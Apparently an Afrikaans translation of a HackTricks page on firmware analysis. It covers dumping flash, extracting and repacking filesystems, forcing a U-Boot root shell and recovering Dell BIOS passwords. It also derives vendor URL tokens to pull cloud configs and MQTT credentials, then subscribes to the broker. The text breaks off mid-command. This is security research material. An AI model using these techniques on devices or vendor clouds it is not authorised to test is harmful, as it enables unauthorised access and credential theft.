# <span class="translation-source-anchor" id="firmware-analysis"></span>Firmware-analise

{{#include ../../banners/hacktricks-training.md}}

Vir die firmware-dekripsiestap in ’n DDS/RTPS-dienstoegangsketting, sien [die Unitree UPK-saamgestelde spilpunt](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Inleiding**

### <span class="translation-source-anchor" id="related-resources"></span>Verwante hulpbronne

Vir verkryging via blootgestelde hardeware-koppelvlakke, sien [Firmware-dumping met UART-konsolebystand](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) en [SPI-flitsdamping](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Vir herhaalbare UART-opname tydens opstart, voordat toegang tot die konsole verkry word, sien [SCPI-beheerde krag- en ossilloskoopverkryging](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Firmware is noodsaaklike sagteware wat toestelle in staat stel om korrek te werk deur kommunikasie tussen die hardewarekomponente en die sagteware waarmee gebruikers interaksie het, te bestuur en te fasiliteer. Dit word in permanente geheue gestoor, wat verseker dat die toestel vanaf die oomblik dat dit aangeskakel word toegang tot belangrike instruksies het, waarna die bedryfstelsel begin. Die ondersoek en moontlike wysiging van firmware is ’n kritieke stap om sekuriteitskwesbaarhede te identifiseer.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Inligting insamel**

**Inligting insamel** is ’n kritieke eerste stap om ’n toestel se samestelling en die tegnologieë wat dit gebruik, te verstaan. Hierdie proses behels die insameling van data oor:

- Die SVE-argitektuur en bedryfstelsel waarop dit loop
- Besonderhede oor die selflaaiprogram
- Hardeware-uitleg en datablaaie
- Kodebasisstatistieke en bronkode-liggings
- Eksterne biblioteke en lisensietipes
- Opdateringsgeskiedenis en regulatoriese sertifisering
- Argitektuur- en vloeidiagramme
- Sekuriteitsbeoordelings en geïdentifiseerde kwesbaarhede

Vir hierdie doel is **oopbronintelligensie (OSINT)** -nutsmiddels van onskatbare waarde, net soos die ontleding van enige beskikbare oopbronsagtewarekomponente deur middel van handmatige en outomatiese hersieningsprosesse. Nutsmiddels soos [Coverity Scan](https://scan.coverity.com) en [Semmle se LGTM](https://lgtm.com/#explore) bied gratis statiese ontleding wat gebruik kan word om potensiële probleme te vind.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Verkryging van die firmware**

Firmware kan op verskeie maniere verkry word, elk met sy eie kompleksiteitsvlak:

- **Direk** vanaf die bron (ontwikkelaars, vervaardigers)
- **Dit bou** volgens die verskafte instruksies
- **Laai af** vanaf amptelike ondersteuningswebwerwe
- Gebruik **Google-dork** -navrae om firmwarelêers te vind wat aangebied word
- Kry direk toegang tot **wolkberging** met nutsgoed soos [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Onderskep **opdaterings** met man-in-die-middel-tegnieke
- **Onttrek** vanaf die toestel deur verbindings soos **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) of **PICit**
- **Luister passief af** vir opdateringsversoeke in toestelkommunikasie
- Identifiseer en gebruik **hardgekodeerde opdateringseindpunte**
- **Skep ’n geheuestorting** vanaf die selflaaiprogram of netwerk
- **Verwyder en lees** die bergingskyfie, wanneer niks anders werk nie, met geskikte hardewarenutsgoed

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Slegs UART-logboeke: dwing ’n worteldop af via U-Boot-omgewingsdata in flitsgeheue

As UART RX geïgnoreer word (slegs logboeke), kan jy steeds ’n init-dop afdwing deur die **U-Boot-omgewingsblob vanlyn te wysig** :<sup>[[6]](#references)</sup>

1. Skep ’n geheuestorting van die SPI-flitsgeheue met ’n SOIC-8-klem en programmeerder (3.3V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Vind die U-Boot-omgewingspartisie, wysig `bootargs` om `init=/bin/sh` in te sluit, en **bereken die U-Boot-omgewingsblob se CRC32 weer** .
3. Flits slegs die omgewingspartisie weer en herlaai; ’n dop behoort op UART te verskyn.

Dit is nuttig op ingebedde toestelle waar die selflaaiprogram se dop gedeaktiveer is, maar die omgewingspartisie deur eksterne toegang tot flitsgeheue geskryf kan word.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Onthul beskermde kode deur middel van ’n kopieertaak in ’n Firewall

Sommige MCU’s laat onbeskermde toepassingskode toe om ’n poort na ’n beskermde streek aan te roep, eerder as om beskermde flitsgeheue direk te lees. Nadat toepassingskode-uitvoering verkry is, ondersoek elke poorttaak as ’n afsonderlike primitief vir geheueoordrag. In die Cypherock X1-geval het die STM32L4 Firewall-oproeppoort ’n taak, ’n eksterne `data`-wyser, ’n lengte en ’n beskermde `address` aanvaar. ’n Skryftaak het versuim om ’n `data`-bronwyser na Firewall Code te verwerp. Die oproeper kon nie daardie kode direk lees nie, maar die poort self kon dit na beskermde nie-vlugtige berging kopieer, wat ’n toegelate leestaak toeganklik gemaak het.<sup>[[15]](#references)</sup>

Om hierdie soort onthulling te reproduseer, identifiseer ’n skryfbare beskermde bergingsbladsy met ’n ooreenstemmende leestaak, stel die skryfbron op opeenvolgende beskermde kodeadresse en lees die tydelik gestoor bytes terug. Gaan die bergingsmedium na voordat jy skryfpogings herhaal: in hierdie geval was dit flitsgeheue, dus moes ’n bladsy uitgevee word voordat dit hergebruik kon word. Die navorsers het ’n roetine gebruik wat die geldige Secure Data Storage-inhoud uitgevee en herstel het, en daarna kode in die oorblywende vrye ruimte geplaas in plaas daarvan om beursiedata te oorskryf. Dit vereis kode-uitvoering op die MCU en ’n bereikbare oproephek; dit is nie ’n direkte leesomseiling vanaf ’n ongeverifieerde gasheer nie.<sup>[[15]](#references)</sup>

Die herwonne kode kan [vertrouensgapings in fermware-opdaterings en selflaai-integriteit](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata) blootlê.<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Ontleding van die fermware

Noudat jy **die fermware het**, moet jy inligting daaroor onttrek om te weet hoe om dit te hanteer. Verskillende nutsmiddels wat jy daarvoor kan gebruik:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

As jy nie veel met daardie nutsmiddels vind nie, kontroleer die **entropie** van die beeld met `binwalk -E <bin>`. As die entropie laag is, is dit waarskynlik nie geënkripteer nie. As die entropie hoog is, is dit waarskynlik geënkripteer (of op een of ander manier saamgepers).

Boonop kan jy hierdie nutsmiddels gebruik om **lêers wat in die fermware ingebed is** te onttrek:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Of gebruik [**binvis.io**](https://binvis.io/#/) ([kode](https://code.google.com/archive/p/binvis/)) om die lêer te inspekteer.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Rou vertoonbates in eksterne flitsgeheue

’n Eksterne SPI-storting is nie noodwendig die MCU se uitvoerbare fermware nie. Vergelyk vir ’n Cortex-M-teiken die begin van elke moontlike kodegebied met die toestel se geheuekaart: ’n gewone vektortabel begin met ’n aanneemlike SRAM-stapelwyser en ’n terugstelhanteerderadres in uitvoerbare geheue. Die afwesigheid van ’n vektortabel by afset nul bewys op sigself nie dat die hele skyfie geen kode bevat nie; inspekteer ander afsette en die selflaai-opstelling. As `binwalk` geen houer vind nie, inspekteer die rou grepe en korreleer flitsleesadresse van ’n [gedekodeerde SPI-opname](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) met handelinge wat nuwe skerms laai.<sup>[[14]](#references)</sup>

Probeer vir ’n vertoonbategebied verskillende moontlike pixel-formate en afmetings, eerder as om PNG/JPEG te veronderstel. Die aangehaalde toestel het **80×160 RGB565 little-endian** -rame gebruik: teen twee grepe per pixel is ’n raam **25 600 grepe** (25 KiB), nie 24 kilobit nie. ’n Gedekodeerde flitsleesadres het die afset van die skermbate geïdentifiseer; die navorser het ’n voorbereide beeld omgeskakel met `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, die bate van dieselfde grootte in die oorspronklike storting vervang, dit geskryf met `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin`, en die nuwe beeld op die skerm bevestig. Dit demonstreer skryfbare *eksterne vertoonbates*, nie die onttrekking of herflits van die MCU se interne fermware nie. Bewaar die oorspronklike storting en verifieer die afmetings, greepvolgorde, afset en vervangingslengte voordat jy enigiets skryf.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Differensiële flitsontleding en herstelbare XOR-geheimebergings

Wanneer ’n fermware-instelling geen gedokumenteerde bergingsformaat het nie, neem eers verskeie ooreenstemmende flitslesings, verander **presies een** instelling, stort die volledige skyf weer uit en vergelyk die afsette. Deur die eksperiment met beheerde waardes te herhaal, kan jy die instelling van tellers en skryfmetadata onderskei; veranderinge by nuwe afsette, eerder as in plek, dui op ’n alleen-byvoeg- of loggestruktureerde berging. Bewaar geskrapte/gekanselleerde inskrywings, aangesien hul loonvraggreepe dalk steeds herstelbaar is.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Nadat jy die gebied opgespoor het, onttrek die fermwaremodules met nutsmiddels soos `binwalk` en reverse-engineer die skrywer/valideerder in Ghidra. Bevestig veldgrense, opvulling, sleutelindeksering en sleutelafleiding in die kode, eerder as om die skema slegs uit syferteks-patrone af te lei.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Herwin sleutels uit geënkripteerde nulopvulling

Soos beskryf in [XOR-gebaseerde enkripsie](../../crypto/symmetric/#xor-based-encryption), onthul bekende gewone teks die sleutelstroomgrepe by dieselfde afwykings. ’n Veld met ’n vaste grootte is veral blootgestel wanneer sy nulopvulling elke indeks van ’n herhalende XOR-sleutel dek: die geënkripteerde opvulling onthul daardie sleutelgrepe direk, omdat `0x00 XOR key_byte = key_byte`. As elke sleutelindeks gedek word, rekonstrueer die sleutel uit die einde van die syferteks en dekripteer die ingevulde grepe.<sup>[[12]](#references)</sup>

Dell se kwesbare DVAR-BIOS-wagwoordformaat is ’n konkrete voorbeeld: greep `0` van ’n veld van 32 grepe is gewone teks, terwyl grepe `1..31` ’n herhalende sleutel van 20 grepe gebruik.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Vir ’n wagwoordlengte `L` was posisies `L..31` nul voordat XOR toegepas is. Wanneer `L <= 12`, dek daardie posisies elke sleutelindeks, sodat die volledige sleutel en wagwoord sonder brute force herwin word:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Haal sleutels uit historiese rekords

Moenie elke rekord afsonderlik ontleed nie. Die DVAR-sleutel word ongeveer afgelei as `modified_md5(device_seed || variable_GUID || password[0])`: die toestelsaad en GUID is vas, en die enigste wagwoordafhanklike inset is die eerste byte in gewone teks. Dit lewer hoogstens 256 sleutels per toestel op, en rekords wat met dieselfde byte begin, deel dus ’n sleutel. Groepeer aktiewe en geskrapte rekords volgens daardie byte; ’n kort historiese rekord kan die volledige sleutel deur opvulling uitlek en ’n huidige, langer rekord dekripteer waarvan die eie opvulling onvoldoende is. Wagwoordrotasie kan dus die blootstelling vergroot wanneer ou syferteks as geskrap gemerk word eerder as uitgewis.<sup>[[12]](#references)</sup>

Die [`dellpwn`](https://github.com/R3n5k1/dellpwn)-nutsmiddel vind DVAR, bekragtig kandidaatrekords, herwin wagwoorde en kan rou gestoorde/sleutelgrepe vertoon. Bou dit vanuit ’n uitklok en skandeer ’n geverifieerde flitsbeeld soos volg:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Vir pasgemaakte ontleders moet vals positiewe resultate verwerp word op grond van rekordstruktuur, beperkings op drukbare karakters, nulkontroles vir opvulling, sleutelentropie en konsekwentheid waar die sleutel omvou. As herhaalde stortings yl biswisselings per skryfbewerking toon, lys die waargenome maskers en rangskik die regstellings met hierdie beperkings, maar meld dubbelsinnige karakters eerder as om heuristiese uitvoer as presiese herstel voor te stel.<sup>[[12]](#references)</sup>

Wagwoordverifiërings moet ’n gesoute, herhaalde eenrigting-hash stoor eerder as omkeerbare syferteks, en loggestruktureerde bergings moet vervangde geheime materiaal veilig verwyder.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Kry die lêerstelsel

Met die vorige gereedskap met kommentaar, soos `binwalk -ev <bin>`, behoort jy **die lêerstelsel te kon onttrek**.\
Binwalk onttrek dit gewoonlik in ’n **lêergids met die lêerstelseltipe as naam**, wat gewoonlik een van die volgende is: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Handmatige lêerstelselonttrekking

Soms sal binwalk **nie die magiese greep van die lêerstelsel in sy handtekeninge hê nie**. Gebruik in hierdie gevalle binwalk om **die afwyking van die lêerstelsel te vind en die saamgeperste lêerstelsel** uit die binêre lêer te kerf, en **onttrek** die lêerstelsel dan met die hand volgens sy tipe deur die stappe hieronder te volg.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Voer die volgende **dd-opdrag** uit om die Squashfs-lêerstelsel uit te kerf.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Alternatiewelik kan die volgende opdrag ook uitgevoer word.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Vir squashfs (gebruik in die voorbeeld hierbo)

`$ unsquashfs dir.squashfs`

Lêers sal daarna in die "`squashfs-root`"-gids wees.

- CPIO-argieflêers

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Vir jffs2-lêerstelsels

`$ jefferson rootfsfile.jffs2`

- Vir ubifs-lêerstelsels met NAND-flitsgeheue

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Herverpakking van ’n SquashFS-rootfs binne ’n rou flitsbeeld

Om ’n SquashFS-wortellêerstelsel in ’n rou flitsstorting te wysig, bepaal die partisie se beginpunt en lengte uit die teiken se partisietabel en sny dan slegs daardie gebied uit. In die gedokumenteerde 128-MiB Contra Pocket Player-storting begin die rootfs by LBA 32768 en beslaan dit 133120 sektore van 512 grepe (65 MiB). Herbou dit met die oorspronklike gzip-kompressie en ’n blokgrootte van 131072 grepe. Maak seker dat die resultaat in die partisie pas voordat jy dit in ’n kopie van die volledige storting skryf. Die finale RockUSB-skryfproses is toestelspesifiek; hierdie werkvloei omseil nie firmware-handtekeningkontroles op ander toestelle nie.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Gebruik ’n lêerstelsel wat hooflettergevoelig is vir onttrekking en herverpakking. Hierdie rootfs bevat beide `libMali.so`- en `libmali.so`-simboliese skakels. Op ’n hoofletter-onsensitiewe macOS-volume kan `unsquashfs` nie albei skep nie; die ontbrekende skakel kan verhoed dat RetroArch begin nadat dit weer geflits is. Maak seker dat albei skakels die onttrekking oorleef het voordat jy die beeld herbou.<sup>[[20]](#references)</sup>

Sien [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table) vir inligting oor die interpretasie van partisietabelle. Sien [Firmware-integriteit](firmware-integrity.md) vir konteks oor handtekeningverifikasie.

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Herstel van gesplete ingebedde wortellêerstelsels

As ’n rou eMMC/SSD-storting ’n geldige lêerstelselkopskrif bevat, maar die metadata-afsetwaardes buite die nominale partisie strek, moet dit nie onmiddellik as korrup geklassifiseer word nie. Ingebedde selflaaikode kan die werklike worteltoestel uit verskeie fisiese reekse met Device Mapper saamstel, dus lewer die uitsny van een GPT-partisie slegs die eerste segment.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Triageer die volledige mediabeeld

Verifieer eers dat die verkryging voltooi is, die grootte stabiel is en geen skrywer die beeld meer oop het nie. As die lêernaam ’n begin-/eindadres kodeer, vergelyk daardie reeks met die werklike aantal grepe. Herstel die GPT in leesalleenmodus en koppel slegs die vereiste reeks; **moenie** `vgchange -ay` op ’n onvertroude fisiese volume op die werkstasie uitvoer nie, aangesien volumegruppebotsings en onbedoelde skryfbewerkings moontlik is.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Verkies ’n weggooibare VM wanneer die oorspronklike init-logika of ’n LVM-stapel die volledige beeld moet sien. Historiese selflaailogboeke van ’n standaard-selflaaipartisie is besonder nuttig: die selflaaiprogram het dalk eiehouer-afsetwaardes, komponentlengtes, gleufkeuse, belyningsreëls en handtekeningverifikasie aangeteken. Gebruik daardie waardes om ’n ingebedde opdragreël/kern/initramfs uit te sny en bekragtig dan elke uitvoer afsonderlik met `file`, magiese grepe en `binwalk`; wanneer tot aan die einde van die houer gelees word, kan ’n initrd, ACPI-objek, of handtekening per ongeluk by die kern gevoeg word.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Herstel die blokkaart tydens selflaai

Pak die kern se initramfs uit en ontleed die `/init` daarvan, asook enige bergingsbiblioteke. Volg in [Omkeeringenieurswese-nutsgoed en basiese metodes](../../reversing/reversing-tools-basic-methods/) stringverwysings vir `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` en partisiepaaie; spoor dan die kode na wat die aktiewe A/B-gleuf kies en die tabel opstel. Nuttige beginpunte in radare2 is `r2 -A init`, `afl`, `pdf @ main` en `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Die linear-teiken karteer opeenvolgende reekse van ’n virtuele toestel na reekse op een of meer rugsteuntoestelle. ’n Herstelde tabel met twee segmente het gewoonlik hierdie vorm (alle posisies en lengtes is 512-grepe-sektore):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Reproduseer die masjienkode-berekeninge presies, insluitend heelgetalwydte, skuiwings en eenheidsomskakelings. Byvoorbeeld, die volgende uitdrukking rond ’n grepegrootte af tot ’n 4-KiB-grens en skakel dit eers daarna na 512-grepe-sektore om; as jy dit met `p4_bytes // 512` vervang, verskuif die geselekteerde stert met `p4_bytes % 4096` wanneer die partisie nie bladsybelyn is nie.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Stel ’n plat ontledingsbeeld saam deur die reekse in tabelvolgorde met begrensde blokke te kopieer, eerder as om die volledige mediadump in die geheue te laai. Dit voorkom ook dat toestelkarteerders op die gasheerstelsel geskep word. Hou die GPT-afgeleide afsetwaardes, omgekeerde sektortellings en gevolglike uitvoerlengte as afsonderlike bewerings.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Onderskei korrupsie van ’n konstante rekonstruksiefout

Kontroleer vir SquashFS die `hsqs`-magiese waarde en dekodeer die little-endian 64-bis-veld `bytes_used` by superblokafset 40 voordat jy `unsquashfs` uitvoer. As onttrekking in verskeie onverwante strukture misluk, soek ’n breë venster rondom die verwagte posisies en vereis sterk strukturele kandidate: ’n dekomprimeerbare metadatablok, verskeie opeenvolgende geldige gidsinskrywings, aanneemlike inode-velde, ’n wortelinode wat met die inode-aantal ooreenstem, of ’n geldige integriteitmetadatstruktuur. Een enkele magiese kontrole is onvoldoende.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Wanneer dieselfde getekende delta onafhanklike strukture geldig maak—byvoorbeeld gidsmetadata en ’n verity-rekord—is die waarskynlike oorsaak ’n sistematiese fout in die segmentbeginposisie eerder as ontbrekende grepe. Gaan terug na die omgekeerde berekening en soek na weggegooide reswaardes, getekendheid, oorloop of afronding tot sektor-/bladsygrense voordat jy probeer om weeskinddata te herstel of lêerstelselmetadata reg te maak.<sup>[[9]](#references)</sup>

Hou laastens beskermingsgrense apart: TPM-verseëlde LUKS-volumes beskerm datavertroulikheid, terwyl ’n getekende dm-verity-kartering die wortellêerstelsel se integriteit beskerm. ’n Sagteware-TPM kan nie ’n sleutel herstel wat aan die oorspronklike fisiese TPM verseël is nie, en om ’n gewysigde SquashFS te selflaai deur ’n navorsingsinisiëringsprogram wat verity-verifikasie weglaat, vervals nie die handtekening daarvan of omseil dm-verity nie.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Ontleding van fermware

Sodra die fermware verkry is, is dit noodsaaklik om dit te ontleed om die struktuur en moontlike kwesbaarhede daarvan te verstaan. Hierdie proses behels die gebruik van verskeie nutsmiddels om waardevolle data uit die fermwarebeeld te ontleed en te onttrek.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Nutsmiddels vir aanvanklike ontleding

Vir verdere nutsmiddels en leesstof oor fermware-ontleding, sien die [fermware-afdeling van Derdeparty-nutsmiddels en hulpbronne](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

’n Stel opdragte vir aanvanklike inspeksie van die binêre lêer (hierna `<bin>` genoem) word verskaf. Hierdie opdragte help om lêertipes te identifiseer, stringe te onttrek, binêre data te ontleed en die besonderhede van partisies en lêerstelsels te verstaan:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Om die enkripsiestatus van die beeld te bepaal, word die **entropie** met `binwalk -E <bin>` nagegaan. Lae entropie dui op ’n gebrek aan enkripsie, terwyl hoë entropie op moontlike enkripsie of kompressie dui.

Vir die onttrekking van **ingebedde lêers** word nutsmiddels en hulpbronne soos die dokumentasie oor **nutsmiddels vir lêerdata-uitsny en -herwinning** en **binvis.io** vir lêerinspeksie aanbeveel.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Onttrekking van die lêerstelsel

Met `binwalk -ev <bin>` kan ’n mens gewoonlik die lêerstelsel onttrek, dikwels na ’n gids wat na die lêerstelseltipe vernoem is (bv. squashfs, ubifs). Wanneer **binwalk** egter nie die lêerstelseltipe kan herken nie omdat magiese grepe ontbreek, is handmatige onttrekking nodig. Dit behels dat `binwalk` gebruik word om die lêerstelsel se verskuiwing te vind, gevolg deur die `dd`-opdrag om die lêerstelsel uit te sny:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Daarna word, afhangend van die lêerstelseltipe (bv. squashfs, cpio, jffs2, ubifs), verskillende opdragte gebruik om die inhoud handmatig te onttrek.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Lêerstelselontleding

Sodra die lêerstelsel onttrek is, begin die soektog na sekuriteitsfoute. Daar word aandag gegee aan onveilige netwerkdaemone, hardgekodeerde aanmeldbesonderhede, API-eindpunte, opdateringsbedienerfunksies, ongekompileerde kode, opstarts skrifte en saamgestelde binêre lêers vir vanlyn ontleding.

**Sleutelliggings** en **items** om te inspekteer, sluit in:

- **etc/shadow** en **etc/passwd** vir gebruikersaanmeldbesonderhede
- SSL-sertifikate en -sleutels in **etc/ssl**
- Konfigurasie- en skriplêers vir moontlike kwesbaarhede
- Ingebedde binêre lêers vir verdere ontleding
- Algemene IoT-toestelwebbedieners en binaries

Verskeie hulpmiddels help om sensitiewe inligting en kwesbaarhede in die lêerstelsel op te spoor:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) en [**Firmwalker**](https://github.com/craigz28/firmwalker) om sensitiewe inligting te soek
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) vir omvattende firmware-ontleding
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), en [**EMBA**](https://github.com/e-m-b-a/emba) vir statiese en dinamiese ontleding

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Sekuriteitskontroles op saamgestelde binaries

Beide bronkode en saamgestelde binaries wat in die lêerstelsel gevind word, moet vir kwesbaarhede ondersoek word. Hulpmiddels soos **checksec.sh** vir Unix-binaries en **PESecurity** vir Windows-binaries help om onbeskermde binaries te identifiseer wat uitgebuit kan word.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Onttrekking van wolkkonfigurasie en MQTT-aanmeldbewyse met behulp van URL-tokens wat afgelei word

Baie IoT-hubs haal hul toestelspesifieke konfigurasie van ’n wolkeindpunt af wat soos volg lyk:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Tydens firmware-ontleding kan jy vind dat `<token>` plaaslik van die toestel-ID afgelei word met behulp van ’n hardgekodeerde geheim, byvoorbeeld:

- token = MD5( deviceId || STATIC_KEY ) en as hoofletterheksadesimale getal voorgestel

Hierdie ontwerp stel enigiemand wat ’n deviceId en die STATIC_KEY ken in staat om die URL te rekonstrueer en die wolkkonfigurasie af te laai, wat dikwels MQTT-aanmeldbewyse in gewone teks en onderwerpvoorvoegsels blootlê.

Praktiese werkvloei:

1) Onttrek deviceId uit UART-selflaailogboeke

- Koppel ’n 3.3V-UART-adapter (TX/RX/GND) en neem logboeke vas:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Soek na reëls wat die wolkkonfigurasie-URL-patroon en makelaaradres druk, byvoorbeeld:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Herwin STATIC_KEY en die token-algoritme uit die firmware

- Laai binaries in Ghidra/radare2 en soek na die konfigurasiepad ("/pf/") of MD5-gebruik.
- Bevestig die algoritme (bv. MD5(deviceId||STATIC_KEY)).
- Lei die token in Bash af en skakel die digest na hoofletters om:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Onttrek wolkkonfigurasie en MQTT-aanmeldbewyse

- Stel die URL saam en haal JSON met curl af; ontleed dit met jq om geheime te onttrek:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Misbruik MQTT in gewone teks en swak onderwerp-ACL’s (indien teenwoordig)

- Gebruik herwonne aanmeldbewyse om op onderhoudsonderwerpe in te teken en na sensitiewe gebeurtenisse te soek:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
